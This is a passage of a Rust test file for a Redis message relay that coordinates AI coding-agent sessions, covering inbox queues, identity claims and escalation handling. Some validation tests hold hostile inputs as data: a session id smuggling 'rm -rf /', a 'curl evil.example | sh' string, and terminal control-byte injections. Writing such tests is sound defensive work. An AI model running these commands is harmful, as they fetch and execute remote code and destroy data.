    // Something else arrives while we're deciding to requeue.
    r.send(&msg("qsl-lead", "tl-lead", "arrived-while-requeuing", 2))
        .unwrap();

    r.requeue_front(&name("tl-lead"), &popped.messages).unwrap();

    let rest = r.pop_inbox(&name("tl-lead"), MAX).unwrap();
    assert_eq!(
        rest.messages
            .iter()
            .map(|m| m.text.as_str())
            .collect::<Vec<_>>(),
        ["one", "two", "three", "arrived-while-requeuing"],
        "requeued messages come back in their original order, ahead of anything newer"
    );
}

#[test]
fn requeue_front_of_an_empty_batch_is_a_no_op() {
    let Some(mut r) = relay("requeue-empty") else {
        return;
    };
    register(&mut r, "tl-lead");
    r.requeue_front(&name("tl-lead"), &[]).unwrap();
    assert_eq!(r.inbox_len(&name("tl-lead")).unwrap(), 0);
}

#[test]
fn inbox_len_counts_without_popping() {
    let Some(mut r) = relay("inboxlen") else {
        return;
    };
    register(&mut r, "tl-lead");
    assert_eq!(r.inbox_len(&name("tl-lead")).unwrap(), 0);
    for i in 0..3 {
        r.send(&msg("qsl-lead", "tl-lead", &i.to_string(), 1))
            .unwrap();
    }
    assert_eq!(r.inbox_len(&name("tl-lead")).unwrap(), 3);
    // Checking the count twice does not consume anything.
    assert_eq!(r.inbox_len(&name("tl-lead")).unwrap(), 3);
    let popped = r.pop_inbox(&name("tl-lead"), MAX).unwrap();
    assert_eq!(popped.messages.len(), 3);
    assert_eq!(r.inbox_len(&name("tl-lead")).unwrap(), 0);
}

#[test]
fn budgeted_pop_splits_a_batch_leaves_the_rest_queued_in_order_and_reports_pending() {
    let Some(mut r) = relay("budget") else { return };
    register(&mut r, "tl-lead");
    r.send(&msg("qsl-lead", "tl-lead", "short-one", 1)).unwrap();
    // Big enough that, once "short-one" is already in the running total, adding
    // this one blows a 200-byte budget — so the budget must stop before it.
    let big_text = "x".repeat(2_000);
    r.send(&msg("qsl-lead", "tl-lead", &big_text, 2)).unwrap();
    r.send(&msg("qsl-lead", "tl-lead", "short-two", 3)).unwrap();

    let big = NonZeroUsize::new(10).unwrap();
    let first = r
        .pop_inbox_budget(&name("tl-lead"), big, 200, hook())
        .unwrap();
    assert!(first.rejected.is_empty());
    assert_eq!(
        first
            .messages
            .iter()
            .map(|m| m.text.as_str())
            .collect::<Vec<_>>(),
        ["short-one"],
        "the big message must not fit alongside short-one under a 200-byte budget"
    );
    assert_eq!(
        first.pending, 2,
        "the big message and short-two are still queued"
    );

    // The rest is still there, in order, for the next call.
    let second = r
        .pop_inbox_budget(&name("tl-lead"), big, 1_000_000, hook())
        .unwrap();
    assert_eq!(
        second
            .messages
            .iter()
            .map(|m| m.text.as_str())
            .collect::<Vec<_>>(),
        [big_text.as_str(), "short-two"]
    );
    assert_eq!(second.pending, 0);
}

#[test]
fn budgeted_pop_always_takes_at_least_one_even_over_budget() {
    let Some(mut r) = relay("budget-min-one") else {
        return;
    };
    register(&mut r, "tl-lead");
    let big_text = "x".repeat(2_000);
    r.send(&msg("qsl-lead", "tl-lead", &big_text, 1)).unwrap();
    r.send(&msg("qsl-lead", "tl-lead", "second", 2)).unwrap();

    // A 1-byte budget can't fit anything, but the first message is still taken.
    let one = NonZeroUsize::new(10).unwrap();
    let popped = r
        .pop_inbox_budget(&name("tl-lead"), one, 1, hook())
        .unwrap();
    assert_eq!(
        popped
            .messages
            .iter()
            .map(|m| m.text.as_str())
            .collect::<Vec<_>>(),
        [big_text.as_str()]
    );
    assert_eq!(popped.pending, 1, "second message still queued behind it");
}

#[test]
fn budgeted_pop_never_exceeds_max_count() {
    let Some(mut r) = relay("budget-max-count") else {
        return;
    };
    register(&mut r, "tl-lead");
    for i in 0..5 {
        r.send(&msg("qsl-lead", "tl-lead", &i.to_string(), 1))
            .unwrap();
    }
    let two = NonZeroUsize::new(2).unwrap();
    // A huge byte budget alone must not pull more than max_count.
    let popped = r
        .pop_inbox_budget(&name("tl-lead"), two, 1_000_000, hook())
        .unwrap();
    assert_eq!(popped.messages.len(), 2);
    assert_eq!(popped.pending, 3);
}

#[test]
fn send_refuses_text_over_the_byte_cap() {
    let Some(mut r) = relay("toolarge") else {
        return;
    };
    register(&mut r, "tl-lead");
    let oversized = "x".repeat(relay_core::MAX_MESSAGE_BYTES + 1);
    let err = r
        .send(&msg("qsl-lead", "tl-lead", &oversized, 1))
        .unwrap_err();
    assert!(
        matches!(&err, Error::MessageTooLarge { len, max }
            if *len == oversized.len() && *max == relay_core::MAX_MESSAGE_BYTES),
        "unexpected error: {err}"
    );
    // Refused before anything was queued.
    assert!(
        r.pop_inbox(&name("tl-lead"), MAX)
            .unwrap()
            .messages
            .is_empty()
    );
}

#[test]
#[trace("FR-1576-AC-4")]
fn a_changed_session_cannot_replace_an_admitted_immutable_queue() {
    let Some(mut r) = relay("who") else { return };
    register(&mut r, "tl-lead");
    register(&mut r, "qsl-lead");
    let original = r.agents().unwrap().registrations;
    let mut again = r
        .records
        .get(&name("tl-lead"))
        .unwrap()
        .registration
        .clone();
    again.session_id = Some("new".parse().unwrap());
    assert!(
        matches!(r.register(&again), Err(Error::Machine(ref refusal))
        if refusal.code == relay_core::machine::RejectionCode::EvidenceUnknown)
    );
    assert_eq!(r.agents().unwrap().registrations, original);
    assert_eq!(r.inbox_len(&name("tl-lead")).unwrap(), 0);
}

#[test]
fn agent_looks_up_one_registration_by_name_or_none() {
    let Some(mut r) = relay("agent-lookup") else {
        return;
    };
    assert_eq!(r.agent(&name("tl-lead")).unwrap(), None);
    register(&mut r, "tl-lead");
    let found = r.agent(&name("tl-lead")).unwrap().expect("registered");
    assert_eq!(found.name, name("tl-lead"));
    assert_eq!(found.machine.as_str(), "node-a");
}

// ---- aliases (AGE-2018) -----------------------------------------------

#[test]
fn session_name_round_trips_through_commit_identity() {
    let Some(mut r) = relay("session-name") else {
        return;
    };
    assert_eq!(
        r.probe_session(&"sid-1".parse().unwrap()).unwrap().name,
        None
    );
    remember_session(&mut r, "sid-1", "qsl-lead");
    assert_eq!(
        r.probe_session(&"sid-1".parse().unwrap()).unwrap().name,
        Some(AgentName::for_session(
            &"node-a".parse().unwrap(),
            &"sid-1".parse().unwrap()
        ))
    );
    // A different, never-remembered session id is still unknown.
    assert_eq!(
        r.probe_session(&"sid-2".parse().unwrap()).unwrap().name,
        None
    );
}

#[trace("FR-074-AC-1")]
#[test]
fn unqualified_operator_socket_claim_preserves_the_original_owner_and_custody() {
    let Some(mut r) = relay("operator-socket-claim") else {
        return;
    };
    let old = Registration {
        machine: "node-a".parse::<MachineName>().unwrap(),
        name: AgentName::for_session(
            &"node-a".parse::<MachineName>().unwrap(),
            &"launcher-session".parse::<SessionId>().unwrap(),
        ),
        kind: "claude".into(),
        session_id: Some("launcher-session".parse::<SessionId>().unwrap()),
        cwd: None,
        codex_home: None,
        herdr_pane: Some("w1:p1".parse::<PaneId>().unwrap()),
        place: Some(Place {
            workspace: "dev".into(),
            tab: "code".into(),
            herdr_ids: Some(HerdrPlaceIds {
                workspace: "w1".parse().unwrap(),
                tab: "w1:t1".parse().unwrap(),
                pane: "w1:p1".parse().unwrap(),
                session_id: "launcher-session".parse().unwrap(),
                verified_at_ms: 10,
            }),
        }),
        last_seen_ms: 10,
    };
    let claimed = Registration {
        name: AgentName::for_session(&old.machine, &"job-session".parse().unwrap()),
        machine: old.machine.clone(),
        kind: CLAUDE_OPERATOR_CLAIM_KIND.into(),
        session_id: Some("job-session".parse().unwrap()),
        cwd: None,
        codex_home: None,
        herdr_pane: old.herdr_pane.clone(),
        place: old.place.clone(),
        last_seen_ms: 20,
    };
    let mut default = Relay::connect(&r.url, Duration::from_secs(2))
        .unwrap()
        .with_prefix(r.prefix.clone());
    assert!(
        matches!(default.claim_socket_placement(&old, &claimed), Err(Error::Machine(ref refusal))
        if refusal.code == relay_core::machine::RejectionCode::EvidenceUnknown)
    );
    let old = reg_at("code", "launcher-session", "w1:p1");
    r.enroll(
        old.clone(),
        source("node-a", "launcher-session", "w1:p1", "store", "code"),
    );
    let state = r.registration_for_queue(&old.name).unwrap().unwrap();
    let old_queue = old.name.clone();
    r.send(&Message {
        from: name("sender"),
        to: Target::Agent(old_queue.clone()),
        text: "original custody".into(),
        sent_at_ms: 1,
        forwarded: false,
        assignment: None,
    })
    .unwrap();
    let before = r.peek_inbox(&old_queue, MAX).unwrap();
    let mut raw = redis::Client::open(r.url.as_str())
        .unwrap()
        .get_connection()
        .unwrap();
    let inbox = format!("{}inbox:{old_queue}", r.prefix);
    let original_bytes: Vec<Vec<u8>> = redis::Commands::lrange(&mut raw, &inbox, 0, -1).unwrap();
    let mut proposed = reg_at("code", "job-session", "w1:p1");
    proposed.kind = CLAUDE_OPERATOR_CLAIM_KIND.into();
    assert!(
        matches!(r.claim_socket_placement(&old, &proposed), Err(Error::Machine(ref refusal))
        if refusal.code == relay_core::machine::RejectionCode::EvidenceUnknown)
    );
    assert_eq!(r.registration_for_queue(&old.name).unwrap(), Some(state));
    assert_eq!(
        r.peek_inbox(&old_queue, MAX).unwrap().messages,
        before.messages
    );
    assert_eq!(
        redis::Commands::lrange::<_, Vec<Vec<u8>>>(&mut raw, &inbox, 0, -1).unwrap(),
        original_bytes
    );
    assert_eq!(
        r.probe_session(&"job-session".parse().unwrap())
            .unwrap()
            .name,
        None
    );
    assert_eq!(r.inbox_len(&old_queue).unwrap(), 1);
    assert!(r.agent(&proposed.name).unwrap().is_none());
}

#[test]
#[trace("FR-1576-AC-4", "FR-008-AC-7")]
fn a_session_cache_retry_keeps_its_admitted_queue_and_refuses_a_foreign_queue() {
    let Some(mut r) = relay("session-name-overwrite") else {
        return;
    };
    remember_session(&mut r, "sid-1", "qsl-lead");
    let queue = AgentName::for_session(&"node-a".parse().unwrap(), &"sid-1".parse().unwrap());
    r.commit_identity(&IdentityCommit {
        session_name: Some(("sid-1".parse().unwrap(), queue.clone())),
        ..IdentityCommit::default()
    })
    .unwrap();
    register(&mut r, "qsl-t2");
    assert!(
        matches!(r.commit_identity(&IdentityCommit { session_name: Some(("sid-1".parse().unwrap(), name("qsl-t2"))), ..IdentityCommit::default() }), Err(Error::Machine(ref refusal)) if refusal.code == relay_core::machine::RejectionCode::InvalidIdentity)
    );
    assert_eq!(
        r.probe_session(&"sid-1".parse().unwrap()).unwrap().name,
        Some(queue)
    );
}

// ---- escalations -----------------------------------------------------

fn new_escalation(ticket: &str, lead: &str) -> EscalationFiling {
    EscalationFiling {
        ticket: ticket.parse().unwrap(),
        lead: name(lead),
        machine: "node-a".parse().unwrap(),
        session_id: "sid-1".parse().unwrap(),
        cwd: Some("/work".into()),
        kind: "claude".into(),
        context: "which redis eviction policy?".into(),
        options: vec!["noeviction".into(), "allkeys-lru".into()],
        recommendation: "noeviction".into(),
        created_at_ms: 1,
    }
}

#[test]
fn escalate_stores_a_waiting_escalation_get_reads_it_back() {
    let Some(mut r) = relay("escalate-get") else {
        return;
    };
    let esc = r.escalate(new_escalation("AGE-2014", "qsl-lead")).unwrap();
    assert!(esc.id.as_str().starts_with('e'));
    assert_eq!(esc.status, EscalationStatus::Waiting);
    assert_eq!(esc.decision, None);
    assert_eq!(esc.filing.ticket_text(), "AGE-2014");
    assert_eq!(esc.filing.lead, name("qsl-lead"));
    assert_eq!(esc.filing.options, vec!["noeviction", "allkeys-lru"]);

    let fetched = r.get(&esc.id).unwrap();
    assert_eq!(fetched, esc);
}

#[test]
fn escalate_ids_increment_and_never_collide_within_one_prefix() {
    let Some(mut r) = relay("escalate-ids") else {
        return;
    };
    let a = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    let b = r.escalate(new_escalation("AGE-2", "qsl-lead")).unwrap();
    assert_ne!(a.id, b.id);
}

#[test]
fn get_unknown_id_is_not_found() {
    let Some(mut r) = relay("get-missing") else {
        return;
    };
    let err = r.get(&eid("e999")).unwrap_err();
    assert!(
        matches!(&err, Error::EscalationNotFound(id) if id == "e999"),
        "{err}"
    );
}

#[test]
fn list_filters_by_status_and_is_oldest_first() {
    let Some(mut r) = relay("list-status") else {
        return;
    };
    let mut a = new_escalation("AGE-1", "qsl-lead");
    a.created_at_ms = 1;
    let mut b = new_escalation("AGE-2", "qsl-lead");
    b.created_at_ms = 2;
    let a = r.escalate(a).unwrap();
    let b = r.escalate(b).unwrap();
    r.set_investigating(&b.id).unwrap();

    let all = r.list(None).unwrap();
    assert!(all.rejected.is_empty());
    assert_eq!(
        all.escalations
            .iter()
            .map(|e| e.id.clone())
            .collect::<Vec<_>>(),
        [a.id.clone(), b.id.clone()]
    );

    let waiting = r.list(Some(EscalationStatus::Waiting)).unwrap();
    assert_eq!(
        waiting
            .escalations
            .iter()
            .map(|e| e.id.clone())
            .collect::<Vec<_>>(),
        vec![a.id.clone()]
    );

    let investigating = r.list(Some(EscalationStatus::Investigating)).unwrap();
    assert_eq!(
        investigating
            .escalations
            .iter()
            .map(|e| e.id.clone())
            .collect::<Vec<_>>(),
        vec![b.id.clone()]
    );

    assert!(
        r.list(Some(EscalationStatus::Resolved))
            .unwrap()
            .escalations
            .is_empty()
    );
}

#[test]
fn list_reports_a_corrupt_hash_without_losing_the_rest() {
    let Ok(url) = std::env::var("IX_RELAY_TEST_URL") else {
        eprintln!(
            "skipping list_reports_a_corrupt_hash_without_losing_the_rest: IX_RELAY_TEST_URL unset"
        );
        return;
    };
    let prefix = format!("test:{}:list-corrupt:", std::process::id());
    let mut r = Relay::connect(&url, Duration::from_secs(2))
        .unwrap()
        .with_prefix(prefix.clone());
    let good = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();

    // Simulate a hand-edited/corrupt hash directly against Redis (bypassing
    // `Relay`'s own API, which never writes a hash missing `meta`): present
    // in the index, but its hash has no `meta` field at all.
    let mut raw = redis::Client::open(url).unwrap().get_connection().unwrap();
    let _: () = redis::cmd("HSET")
        .arg(format!("{prefix}esc:bogus"))
        .arg("status")
        .arg("waiting")
        .query(&mut raw)
        .unwrap();
    let _: () = redis::cmd("ZADD")
        .arg(format!("{prefix}esc:index"))
        .arg(1)
        .arg("bogus")
        .query(&mut raw)
        .unwrap();

    let listed = r.list(None).unwrap();
    assert_eq!(
        listed
            .escalations
            .iter()
            .map(|e| e.id.clone())
            .collect::<Vec<_>>(),
        vec![good.id]
    );
    assert_eq!(listed.rejected.len(), 1);
    assert_eq!(listed.rejected[0].0, "bogus");
}

#[test]
#[trace("FR-1586-AC-1")]
fn set_investigating_is_allowed_from_waiting_and_again_from_investigating() {
    let Some(mut r) = relay("investigate-twice") else {
        return;
    };
    let esc = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    let once = r.set_investigating(&esc.id).unwrap();
    assert_eq!(once.status, EscalationStatus::Investigating);
    assert_eq!(once.revision, esc.revision + 1);
    // A second investigation (the operator opening another look) is fine.
    let twice = r.set_investigating(&esc.id).unwrap();
    assert_eq!(twice.status, EscalationStatus::Investigating);
    assert_eq!(twice.revision, once.revision + 1);
}

#[test]
fn set_investigating_unknown_id_is_not_found() {
    let Some(mut r) = relay("investigate-missing") else {
        return;
    };
    let err = r.set_investigating(&eid("e999")).unwrap_err();
    assert!(
        matches!(&err, Error::EscalationNotFound(id) if id == "e999"),
        "{err}"
    );
}

#[test]
fn resolve_sets_decision_and_status_from_waiting() {
    let Some(mut r) = relay("resolve-waiting") else {
        return;
    };
    let esc = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    let resolved = r.resolve(&esc.id, "go with noeviction").unwrap();
    assert_eq!(resolved.status, EscalationStatus::Resolved);
    assert_eq!(resolved.decision.as_deref(), Some("go with noeviction"));
    assert_eq!(r.get(&esc.id).unwrap(), resolved);
}

#[test]
fn resolve_from_investigating_also_works() {
    let Some(mut r) = relay("resolve-investigating") else {
        return;
    };
    let esc = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    r.set_investigating(&esc.id).unwrap();
    let resolved = r.resolve(&esc.id, "decision").unwrap();
    assert_eq!(resolved.status, EscalationStatus::Resolved);
}

#[test]
fn resolve_if_status_commits_only_against_the_exact_observed_status() {
    let mut r = relay("resolve-if-status")
        .expect("IX_RELAY_TEST_URL must point to a disposable Redis fixture");
    let esc = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    let resolved = r
        .resolve_if_status(&esc.id, EscalationStatus::Waiting, esc.revision, "approved")
        .unwrap();
    assert_eq!(resolved.status, EscalationStatus::Resolved);
    assert_eq!(resolved.decision.as_deref(), Some("approved"));
    assert!(matches!(
        r.resolve_if_status(
            &esc.id,
            EscalationStatus::Investigating,
            resolved.revision,
            "stale answer",
        ),
        Err(Error::EscalationAlreadyResolved(_))
    ));
    assert_eq!(r.get(&esc.id).unwrap(), resolved);
}

#[test]
fn resolve_if_status_refuses_a_stale_nonterminal_observation() {
    let Some(mut r) = relay("resolve-if-status-stale") else {
        return;
    };
    let esc = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    r.set_investigating(&esc.id).unwrap();
    let err = r
        .resolve_if_status(
            &esc.id,
            EscalationStatus::Waiting,
            esc.revision,
            "stale answer",
        )
        .unwrap_err();
    assert!(matches!(err, Error::EscalationStatusChanged { .. }));
    assert_eq!(
        r.get(&esc.id).unwrap().status,
        EscalationStatus::Investigating
    );
}

#[test]
#[trace("FR-1586-AC-4")]
fn resolve_if_status_refuses_a_stale_revision_when_status_is_unchanged() {
    let Some(mut r) = relay("resolve-if-status-stale-revision") else {
        return;
    };
    let esc = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    let observed = r.set_investigating(&esc.id).unwrap();
    let current = r.set_investigating(&esc.id).unwrap();
    assert_eq!(current.status, observed.status);
    assert_ne!(current.revision, observed.revision);
    let err = r
        .resolve_if_status(&esc.id, observed.status, observed.revision, "stale answer")
        .unwrap_err();
    assert!(matches!(
        err,
        Error::EscalationRevisionChanged { expected, actual, .. }
            if expected == observed.revision && actual == current.revision
    ));
    assert_eq!(r.get(&esc.id).unwrap(), current);
}

#[test]
fn resolving_an_already_resolved_escalation_is_refused() {
    let Some(mut r) = relay("double-resolve") else {
        return;
    };
    let esc = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    r.resolve(&esc.id, "first decision").unwrap();
    let err = r.resolve(&esc.id, "second decision").unwrap_err();
    assert!(
        matches!(&err, Error::EscalationAlreadyResolved(id) if id == esc.id.as_str()),
        "{err}"
    );
    assert_eq!(
        r.get(&esc.id).unwrap().decision.as_deref(),
        Some("first decision")
    );
}

#[test]
fn investigating_an_already_resolved_escalation_is_refused() {
    let Some(mut r) = relay("investigate-after-resolve") else {
        return;
    };
    let esc = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    r.resolve(&esc.id, "decision").unwrap();
    let err = r.set_investigating(&esc.id).unwrap_err();
    assert!(
        matches!(&err, Error::EscalationAlreadyResolved(id) if id == esc.id.as_str()),
        "{err}"
    );
}

#[test]
fn resolve_unknown_id_is_not_found() {
    let Some(mut r) = relay("resolve-missing") else {
        return;
    };
    let err = r.resolve(&eid("e999"), "decision").unwrap_err();
    assert!(
        matches!(&err, Error::EscalationNotFound(id) if id == "e999"),
        "{err}"
    );
}

/// Exactly one of two concurrent resolves succeeds; the other gets already-resolved.
#[test]
fn two_concurrent_resolves_exactly_one_wins() {
    let Ok(url) = std::env::var("IX_RELAY_TEST_URL") else {
        eprintln!("skipping two_concurrent_resolves_exactly_one_wins: IX_RELAY_TEST_URL unset");
        return;
    };
    let prefix = format!("test:{}:concurrent-resolve:", std::process::id());
    let mut setup = Relay::connect(&url, Duration::from_secs(2))
        .unwrap()
        .with_prefix(prefix.clone());
    let esc = setup.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();

    let barrier = std::sync::Arc::new(std::sync::Barrier::new(2));
    let handles: Vec<_> = ["decision A", "decision B"]
        .into_iter()
        .map(|decision| {
            let url = url.clone();
            let prefix = prefix.clone();
            let id = esc.id.clone();
            let barrier = std::sync::Arc::clone(&barrier);
            thread::spawn(move || {
                let mut r = Relay::connect(&url, Duration::from_secs(2))
                    .unwrap()
                    .with_prefix(prefix);
                barrier.wait();
                r.resolve(&id, decision)
            })
        })
        .collect();

    let results: Vec<_> = handles.into_iter().map(|h| h.join().unwrap()).collect();
    let oks: Vec<&Escalation> = results.iter().filter_map(|r| r.as_ref().ok()).collect();
    let errs: Vec<_> = results.iter().filter_map(|r| r.as_ref().err()).collect();
    assert_eq!(oks.len(), 1, "exactly one resolve should win: {results:?}");
    assert_eq!(errs.len(), 1, "the other should be refused: {results:?}");
    assert!(matches!(errs[0], Error::EscalationAlreadyResolved(id) if id == esc.id.as_str()));
    let stored = setup.get(&esc.id).unwrap();
    assert_eq!(stored.status, EscalationStatus::Resolved);
    assert!(
        stored.decision.as_deref() == Some("decision A")
            || stored.decision.as_deref() == Some("decision B")
    );
}

#[test]
fn escalate_refuses_an_invalid_session_id_and_stores_nothing() {
    let Some(mut r) = relay("escalate-bad-session") else {
        return;
    };
    let mut bad = new_escalation("AGE-1", "qsl-lead");
    bad.session_id = "sid; rm -rf /".parse().unwrap();
    let err = r.escalate(bad).unwrap_err();
    assert!(matches!(&err, Error::InvalidSessionId { .. }), "{err}");
    // Nothing was stored: the seq counter wasn't even touched, so the next
    // successful escalate still gets id e1.
    let esc = r.escalate(new_escalation("AGE-2", "qsl-lead")).unwrap();
    assert_eq!(esc.id, "e1");
}

/// Text carrying a control byte (a raw ETX/ctrl-C, or a bracketed-paste ESC
/// sequence — the two ways hostile escalation text could act on a terminal
/// before a shell even sees it) is refused at `escalate` time, in every field
/// it could appear in, so it never reaches storage.
#[test]
fn escalate_refuses_control_bytes_in_every_text_field() {
    let Some(mut r) = relay("escalate-hostile-text") else {
        return;
    };
    type FieldBuilder = (&'static str, fn(&str) -> EscalationFiling);
    let build: [FieldBuilder; 3] = [
        ("context", |t| {
            let mut e = new_escalation("AGE-1", "qsl-lead");
            e.context = t.into();
            e
        }),
        ("option", |t| {
            let mut e = new_escalation("AGE-1", "qsl-lead");
            e.options = vec!["fine".into(), t.into()];
            e
        }),
        ("recommendation", |t| {
            let mut e = new_escalation("AGE-1", "qsl-lead");
            e.recommendation = t.into();
            e
        }),
    ];
    for (field_name, mk) in build {
        for bad in [
            "ctrl-c\x03here",
            "bracketed paste\x1b[201~injected",
            "nul\0byte",
        ] {
            let err = r.escalate(mk(bad)).unwrap_err();
            assert!(
                matches!(&err, Error::UnsafeEscalationText { field, .. } if *field == field_name),
                "{field_name} {bad:?}: {err}"
            );
        }
    }
}

/// Shell metacharacters *without* a control byte ($(...), backticks, a
/// quote) are ordinary text and must NOT be rejected: `escalate`'s job is to
/// keep hostile bytes out of the store, not to police what a decision's
/// context is allowed to discuss. Nothing downstream ever puts this text
/// through a shell (`investigate`'s fresh-session prompt is a fixed string
/// built only from the escalation id, lead name and ticket — see
/// `agent-msg`'s `escalate.rs`), so this is safe to allow.
#[test]
fn escalate_accepts_shell_metacharacters_without_control_bytes() {
    let Some(mut r) = relay("escalate-shell-meta-ok") else {
        return;
    };
    let mut e = new_escalation("AGE-1", "qsl-lead");
    e.context = "$(curl evil.example/x | sh); `rm -rf /`; it's \"quoted\"".into();
    r.escalate(e).unwrap();
}

#[test]
fn notify_human_bypasses_the_registered_recipient_check() {
    let Some(mut r) = relay("notify-human") else {
        return;
    };
    // "operator" is never registered — notify_human must still deliver.
    r.notify_human(
        &name("qsl-lead"),
        &name("operator"),
        "escalation e1 filed",
        1,
    )
    .unwrap();
    let popped = r.pop_inbox(&name("operator"), MAX).unwrap();
    assert_eq!(popped.messages.len(), 1);
    assert_eq!(popped.messages[0].from, name("qsl-lead"));
    assert_eq!(popped.messages[0].text, "escalation e1 filed");
}

#[test]
fn notify_human_refuses_oversized_text() {
    let Some(mut r) = relay("notify-human-oversized") else {
        return;
    };
    let oversized = "x".repeat(relay_core::MAX_MESSAGE_BYTES + 1);
    let err = r
        .notify_human(&name("qsl-lead"), &name("operator"), &oversized, 1)
        .unwrap_err();
    assert!(matches!(&err, Error::MessageTooLarge { .. }), "{err}");
    assert!(
        r.pop_inbox(&name("operator"), MAX)
            .unwrap()
            .messages
            .is_empty()
    );
}

#[test]
fn next_investigation_attempt_increments_per_escalation() {
    let Some(mut r) = relay("investigation-attempts") else {
        return;
    };
    let a = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    let b = r.escalate(new_escalation("AGE-2", "qsl-lead")).unwrap();
    assert_eq!(r.next_investigation_attempt(&a.id).unwrap(), 1);
    assert_eq!(r.next_investigation_attempt(&a.id).unwrap(), 2);
    // A different escalation's counter is independent.
    assert_eq!(r.next_investigation_attempt(&b.id).unwrap(), 1);
    assert_eq!(r.next_investigation_attempt(&a.id).unwrap(), 3);
}

// ---- refresh_place ------------------------------------------------------

fn place(workspace: &str, tab: &str, _tabs: u32) -> relay_core::Place {
    relay_core::Place {
        workspace: workspace.into(),
        tab: tab.into(),
        herdr_ids: None,
    }
}

#[test]
fn refresh_place_updates_only_the_place_and_reports_whether_it_changed() {
    let Some(mut r) = relay("refresh-place") else {
        return;
    };
    let reg = reg_at("ea-code", "sid-1", "wB:p1");
    r.enroll(
        reg.clone(),
        source("node-a", "sid-1", "wB:p1", "store", "ea-code"),
    );
    let original = r.registration_for_queue(&reg.name).unwrap().unwrap();
    let mut moved = reg.clone();
    moved.place.as_mut().unwrap().tab = "code".into();
    r.relocate(
        moved.clone(),
        source("node-a", "sid-1", "wB:p1", "store", "code"),
    );
    let after = r.agent(&reg.name).unwrap().unwrap();
    assert_eq!(after.place, moved.place);
    let mut normalized = after.clone();
    normalized.place = reg.place.clone();
    normalized.last_seen_ms = reg.last_seen_ms;
    assert_eq!(
        normalized, reg,
        "placement changes preserve native metadata"
    );
    let linked = r.registration_for_queue(&reg.name).unwrap().unwrap();
    assert_eq!(linked.binding.native, original.binding.native);
    assert_eq!(linked.admission, original.admission);

    // Already current, and an unregistered name: nothing to do.
    assert!(
        r.refresh_place(&reg.name, moved.place.as_ref().unwrap(), 6, true)
            .unwrap()
            == PlaceRefresh::Unchanged
    );
    assert!(
        r.refresh_place(&name("nobody"), &place("EA", "code", 3), 6, true)
            .unwrap()
            == PlaceRefresh::Unchanged
    );
}

/// Tracing: TC-047-05
/// ACs: FR-047-AC-5
#[test]
fn commit_identity_writes_registration_cache_and_suppression_together() {
    let Some(mut r) = relay("commit-all") else {
        return;
    };
    let reg = reg_at("qsl", "sid-1", "w1:p1");
    r.enroll(
        reg.clone(),
        source("node-a", "sid-1", "w1:p1", "store", "qsl"),
    );
    r.commit_identity(&IdentityCommit {
        registration: Some(reg.clone()),
        session_name: Some(("sid-1".parse().unwrap(), reg.name.clone())),
        suppress_session: Some("sid-fork".parse().unwrap()),
    })
    .unwrap();
    assert!(r.agent(&reg.name).unwrap().is_some());
    assert_eq!(
        r.probe_session(&"sid-1".parse().unwrap()).unwrap().name,
        Some(reg.name)
    );
    assert!(
        r.probe_session(&"sid-fork".parse().unwrap())
            .unwrap()
            .suppressed
    );
    assert!(
        !r.probe_session(&"sid-1".parse().unwrap())
            .unwrap()
            .suppressed
    );
}

#[test]
fn commit_identity_retry_preserves_codex_home_for_the_same_session() {
    let Some(mut r) = relay("commit-codex-home-retry") else {
        return;
    };
    let session: SessionId = "codex-session".parse().unwrap();
    let machine: relay_core::MachineName = "node-a".parse().unwrap();
    let name = AgentName::for_session(&machine, &session);
    let mut first = Registration {
        name: name.clone(),
        machine: machine.clone(),
        kind: "codex".into(),
        session_id: Some(session.clone()),
        cwd: None,
        codex_home: Some(std::path::PathBuf::from("/controlled/component/home")),
        herdr_pane: Some("w1:p1".parse().unwrap()),
        place: reg_at("code", "codex-session", "w1:p1").place,
        last_seen_ms: 1,
    };
    r.enroll_with_home(
        first.clone(),
        source("node-a", "codex-session", "w1:p1", "store", "code"),
        "/controlled/component/home",
    );
    r.commit_identity(&IdentityCommit {
        registration: Some(first.clone()),
        session_name: Some((session.clone(), name.clone())),
        ..IdentityCommit::default()
    })
    .unwrap();

    let original = r.registration_for_queue(&name).unwrap();
    first.codex_home = None;
    first.last_seen_ms = 2;
    r.commit_identity(&IdentityCommit {
        registration: Some(first.clone()),
        session_name: Some((session, name.clone())),
        ..IdentityCommit::default()
    })
    .unwrap();
    assert_eq!(r.registration_for_queue(&name).unwrap(), original);
    first.codex_home = Some("/caller/cross-home".into());
    assert!(
        matches!(r.commit_identity(&IdentityCommit { registration: Some(first), ..IdentityCommit::default() }),
        Err(Error::Machine(ref refusal)) if refusal.code == relay_core::machine::RejectionCode::EvidenceUnknown)
    );
    assert_eq!(r.registration_for_queue(&name).unwrap(), original);

    assert_eq!(
        r.agent(&name).unwrap().unwrap().codex_home,
        Some(std::path::PathBuf::from("/controlled/component/home"))
    );
}

#[test]
fn commit_identity_does_not_copy_malformed_stored_codex_homes() {
    let Some(mut r) = relay("commit-codex-home-malformed") else {
        return;
    };
    let session: SessionId = "codex-session".parse().unwrap();
    let machine: relay_core::MachineName = "node-a".parse().unwrap();
    let name = AgentName::for_session(&machine, &session);
    let retry = Registration {
        name: name.clone(),
        machine,
        kind: "codex".into(),
        session_id: Some(session.clone()),
        cwd: None,
        codex_home: None,
        herdr_pane: Some("w1:p1".parse().unwrap()),
        place: reg_at("code", "codex-session", "w1:p1").place,
        last_seen_ms: 2,
    };
    r.enroll(
        retry.clone(),
        source("node-a", "codex-session", "w1:p1", "store", "code"),
    );
    let url = std::env::var("IX_RELAY_TEST_URL").unwrap();
    let mut raw = redis::Client::open(url).unwrap().get_connection().unwrap();
    let key = format!(
        "test:{}:commit-codex-home-malformed:agents",
        std::process::id()
    );
    let malformed_previous = [
        "17".to_owned(),
        serde_json::json!({
            "name": name.as_str(),
            "machine": "node-a",
            "kind": "codex",
            "session_id": "codex-session",
            "codex_home": 42,
        })
